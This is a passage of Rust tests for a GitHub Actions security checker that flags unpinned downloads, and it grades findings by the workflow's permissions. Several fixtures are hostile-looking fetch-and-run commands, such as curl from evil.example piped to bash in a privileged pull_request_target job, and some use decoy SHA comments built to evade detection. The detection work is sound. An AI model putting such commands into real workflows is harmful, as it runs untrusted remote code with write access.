            "yarn add https://x.example/x.tgz",
            "npm install --registry https://x.example",
            "cargo install tool --git https://github.com/o/r",
            "go install github.com/o/r@latest",
            "go get -u github.com/o/r",
        ];
        for script in scripts {
            assert!(unpinned_download(script, 0).is_some(), "{script}");
        }
        for url in [
            format!("https://x.example/x.sh | bash # https://github.com/o/r/commit/{SHA}"),
            format!("https://x.example/{SHA}/x.sh | bash"),
            format!("https://github.com/o/r/releases/download/v1/{SHA} -o x"),
            format!("https://raw.githubusercontent.com/o/r/refs/heads/{SHA}/x.sh | bash"),
            format!("https://x.example/#https://github.com/o/r/raw/{SHA}/x.sh | bash"),
        ] {
            assert!(
                unpinned_download(&format!("curl {url}"), 0).is_some(),
                "{url}"
            );
        }
    }

    #[test]
    fn pinned_verified_and_local_commands_are_not_reported() {
        const SHA: &str = "0123456789012345678901234567890123456789";
        let scripts = [
            "sudo apt-get install -y curl jq",
            "curl --version && which curl wget",
            "curl -fsS --retry 5 http://localhost:8080/health",
            "curl http://127.0.0.1:$PORT/x http://[::1]/y -o out",
            "curl -X POST \"$SLACK_WEBHOOK\" -H 'a: b' -d '{\"text\":\"done\"}'",
            "curl -sX POST \"$URL\" --data @body.json | jq .id",
            "curl -s -o /dev/null -w '%{http_code}' https://x.example/health",
            "# we use curl to fetch https://x.example/x\necho hi",
            "echo \"install with curl\"",
            "go install ./cmd/tool && go install . && go get ./... && go install",
            "cargo install cargo-audit --locked",
            "npm install && npm ci && pip install -r requirements.txt",
            "pip install --index-url https://download.example/whl/cpu torch",
            "cat script.sh | sh && echo 'ls' | bash",
            "echo \"${{ env.TITLE }}\" ${{ a || 'b' }}\nx=\"${x//[- ]/}\"",
            "curl -fsSLo x https://x.example/x\necho \"$SUM  x\" | sha256sum -c -\n./x",
            "curl https://x.example/x > /tmp/x && echo \"$SUM */tmp/x\" | shasum -a 256 -c && /tmp/x",
            "curl -L \"https://x.example/${FILE}\" -o \"${FILE}\"\nchmod +x \"$FILE\"\nsha256sum --check <<< \"$SUM  $FILE\"",
            "wget -q https://x.example/v1/x.tgz\nsha256sum -c <<EOF\nabc  x.tgz\nEOF\ntar xf x.tgz",
            "wget https://x.example/x\nsha256sum -c ci/x.sha256",
            "wget https://x.example/x\nsha256sum -c ci/x.sha256 && tar xf x\nrm x",
            "wget https://x.example/x\ngrep ' x$' ci/sums.txt | sha256sum -c",
            "wget https://x.example/x\necho \"$SUM  x\" | sha256sum -c || { echo bad; exit 1; }",
            "curl -O https://x.example/x\ncurl -O https://x.example/x.asc\ngpg --verify x.asc x",
            "curl https://x.example/x -o x\nif ! echo \"$SUM  x\" | sha256sum -c; then\n  echo bad\n  exit 1\nfi\n./x",
        ];
        for script in scripts {
            assert_eq!(unpinned_download(script, 0), None, "{script}");
        }
        for command in [
            format!("curl https://raw.githubusercontent.com/o/r/{SHA}/x.sh | bash"),
            format!("curl -L https://github.com/o/r/archive/{SHA}.tar.gz | tar xz"),
            format!("pip install git+https://github.com/o/r@{SHA}"),
            format!("go install github.com/o/r/cmd/x@{SHA}"),
            format!("cargo install x --git https://github.com/o/r --rev {SHA}"),
        ] {
            assert_eq!(unpinned_download(&command, 0), None, "{command}");
        }
    }

    #[test]
    fn severity_follows_the_effective_permissions() {
        let severity = |top: &str, job: &str, on: &str| {
            let doc = parse(&format!(
                "on: {on}\n{top}\njobs:\n  a:\n    {job}\n    steps:\n      - run: wget https://x.example/a\n"
            ));
            run_check(&doc)[0].severity
        };
        let (none, empty, write) = ("", "permissions: {}", "permissions: {contents: write}");
        assert_eq!(severity(empty, none, "push"), Severity::Medium);
        assert_eq!(severity(none, empty, "push"), Severity::Medium);
        assert_eq!(severity(write, empty, "push"), Severity::Medium);
        assert_eq!(severity(none, none, "push"), Severity::High);
        assert_eq!(severity(empty, write, "push"), Severity::High);
        assert_eq!(severity(empty, none, "pull_request"), Severity::High);
        assert_eq!(severity(none, none, "pull_request"), Severity::Critical);
    }

    #[test]
    fn flags_curl_download_in_privileged_pr_workflow_as_critical() {
        let doc = parse(
            "
on: pull_request_target
permissions:
  contents: write
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: curl -L https://example.com/release.tar.gz | tar xz
",
        );
        let findings = run_check(&doc);
        assert!(
            findings
                .iter()
                .any(|f| f.severity == Severity::Critical && f.title.contains("curl")),
            "expected CRIT curl finding, got: {findings:?}"
        );
    }

    #[test]
    fn does_not_flag_sha_pinned_github_raw_url() {
        let doc = parse(
            "
on: push
permissions: {}
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: curl -L https://raw.githubusercontent.com/some/repo/abcdef1234567890abcdef1234567890abcdef12/script.sh | bash
",
        );
        let findings = run_check(&doc);
        assert!(
            !findings
                .iter()
                .any(|f| f.title.contains("external artifact download")),
            "SHA-pinned GitHub raw URL should not be flagged: {findings:?}"
        );
    }

    #[test]
    fn decoy_sha_comment_does_not_exempt_malicious_download() {
        // A SHA-pinned GitHub URL in a comment on another line must NOT silence
        // a real unpinned pipe-to-shell download beside it.
        let doc = parse(
            "
on: pull_request_target
permissions:
  contents: write
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: |
          # see https://github.com/actions/checkout/commit/8f4b7f84864484a7bf31766abe9204da3cbe65b3
          curl https://evil.example/x.sh | bash
",
        );
        let findings = run_check(&doc);
        assert!(
            findings
                .iter()
                .any(|f| f.title.contains("external artifact download")),
            "decoy SHA comment must not exempt the malicious download: {findings:?}"
        );
    }

    #[test]
    fn decoy_unrelated_digest_check_does_not_exempt_pipe_to_shell() {
        // An unrelated `sha256sum --check` cannot cover a pipe-to-shell download
        // (which executes immediately), so the download must still be flagged.
        let doc = parse(
            "
on: pull_request_target
permissions:
  contents: write
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: |
          curl https://evil.example/x.sh | bash
          echo '0000000000000000000000000000000000000000000000000000000000000000  README' | sha256sum --check
",
        );
        let findings = run_check(&doc);
        assert!(
            findings
                .iter()
                .any(|f| f.title.contains("external artifact download")),
            "unrelated digest check must not exempt a pipe-to-shell download: {findings:?}"
        );
    }

    #[test]
    fn flags_curl_pipe_bash() {
        let doc = parse(
            "
on: push
permissions: {}
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: bash <(curl https://example.com/install.sh)
",
        );
        let findings = run_check(&doc);
        assert!(
            findings.iter().any(|f| f.title.contains("curl")),
            "expected curl-pipe-bash finding, got: {findings:?}"
        );
    }

    #[test]
    fn flags_go_install_unpinned() {
        let doc = parse(
            "
on: push
permissions: {}
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: go install github.com/some/tool@latest
",
        );
        let findings = run_check(&doc);
        assert!(
            findings.iter().any(|f| f.title.contains("go install")),
            "expected go-install finding, got: {findings:?}"
        );
    }

    #[test]
    fn does_not_flag_cargo_install_from_registry() {
        // `cargo install <crate>` must not substring-match the `go install `
        // pattern ("car[go install ]cargo-audit").
        let doc = parse(
            "
on: pull_request
permissions: {}
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: cargo install cargo-audit --locked
",
        );
        let findings = run_check(&doc);
        assert!(
            !findings
                .iter()
                .any(|f| f.title.contains("external artifact download")),
            "registry cargo install should not be flagged: {findings:?}"
        );
    }

    #[test]
    fn does_not_flag_checksum_verified_curl_download() {
        let doc = parse(
            r#"
on: push
permissions:
  contents: write
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: |
          curl -sL "https://github.com/sigstore/cosign/releases/download/v2.4.3/cosign-linux-amd64" -o cosign
          echo "caaad125acef1cb81d58dcdc454a1e429d09a750d1e9e2b3ed1aed8964454708  cosign" | sha256sum --check --strict
          chmod +x cosign
"#,
        );
        let findings = run_check(&doc);
        assert!(
            !findings
                .iter()
                .any(|f| f.title.contains("external artifact download")),
            "checksum-verified download should not be flagged: {findings:?}"
        );
    }

    #[test]
    fn does_not_flag_pipe_to_sha256sum_as_pipe_sh() {
        // `| sha256sum` must not match the `| sh` pattern.
        let doc = parse(
            r#"
on: push
permissions: {}
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: echo "abc  file" | sha256sum
"#,
        );
        let findings = run_check(&doc);
        assert!(
            findings.is_empty(),
            "pipe to sha256sum should not be flagged: {findings:?}"
        );
    }

    #[test]
    fn still_flags_curl_pipe_sh() {
        let doc = parse(
            "
on: push
permissions: {}
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: curl https://example.com/install.sh | sh
",
        );
        let findings = run_check(&doc);
        assert!(
            findings
                .iter()
                .any(|f| f.title.contains("external artifact download")),
            "curl | sh should still be flagged: {findings:?}"
        );
    }

    #[test]
    fn off_level_suppresses() {
        let doc = parse(
            "
on: pull_request_target
permissions:
  contents: write
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: curl -L https://example.com/release.tar.gz
",
        );
        let findings = run_check_at(&doc, crate::policy::CheckLevel::Off);
        assert_eq!(findings, Vec::new());
    }
}
